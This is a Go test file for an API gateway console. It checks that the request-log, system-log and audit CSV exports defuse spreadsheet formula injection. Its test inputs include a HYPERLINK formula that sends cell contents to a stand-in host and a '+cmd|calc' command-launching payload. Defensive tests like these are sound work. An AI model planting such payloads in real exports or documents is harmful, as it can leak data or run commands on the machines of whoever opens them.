package web

import (
	"encoding/csv"
	"strings"
	"testing"
	"time"

	"gateway42/internal/logging"
)

// Every CSV the console writes can carry text an API caller chose: a model
// name, a User-Agent, a prompt. A cell that starts with = + - @ tab or CR
// runs as a formula in a spreadsheet, so it gets a leading apostrophe, as
// the Usage CSV already does (TestUsageCSVDefusesFormulas).

func csvCells(t *testing.T, body string) map[string]bool {
	t.Helper()
	rows, err := csv.NewReader(strings.NewReader(body)).ReadAll()
	if err != nil {
		t.Fatalf("not a CSV: %v\n%.300s", err, body)
	}
	cells := map[string]bool{}
	for _, row := range rows {
		for _, c := range row {
			cells[c] = true
		}
	}
	return cells
}

func TestRequestLogExportDefusesFormulas(t *testing.T) {
	r := usageSetup(t)
	seedUse(t, time.Now().Add(-time.Hour), "", "alice", "", `=HYPERLINK("http://x/?"&A2,"open")`, "studio", 404, 0, 0, "")
	if _, err := db.Exec(`UPDATE request_logs SET user_agent = '+cmd|calc'`); err != nil {
		t.Fatal(err)
	}
	cells := csvCells(t, usageGet(t, r, "/admin/export-logs"))
	for _, want := range []string{`'=HYPERLINK("http://x/?"&A2,"open")`, `'+cmd|calc`} {
		if !cells[want] {
			t.Errorf("no cell %q", want)
		}
	}
}

func TestGatewayLogExportDefusesFormulas(t *testing.T) {
	r := usageSetup(t)
	syslogBuf.Clear()
	t.Cleanup(syslogBuf.Clear)
	syslogBuf.Add(logging.Entry{TS: "2026-12-18T10:00:00", Level: "WARN", Name: "gateway42", Msg: "@SUM(1+1)"})
	if cells := csvCells(t, usageGet(t, r, "/admin/logs/system/export")); !cells["'@SUM(1+1)"] {
		t.Errorf("the message cell is not defused: %v", cells)
	}
}

func TestAuditExportDefusesFormulas(t *testing.T) {
	r := usageSetup(t)
	if err := st.CreateUser("bob", "sk-gw-bob", 10); err != nil {
		t.Fatal(err)
	}
	if _, err := db.Exec(`INSERT INTO logs(user_id, model, prompt, response, ts) VALUES (1, 'm', '=1+1', '-2+3', ?)`,
		time.Now().UTC().Format(time.RFC3339)); err != nil {
		t.Fatal(err)
	}
	cells := csvCells(t, usageGet(t, r, "/export/1"))
	for _, want := range []string{"'=1+1", "'-2+3"} {
		if !cells[want] {
			t.Errorf("no cell %q", want)
		}
	}
}
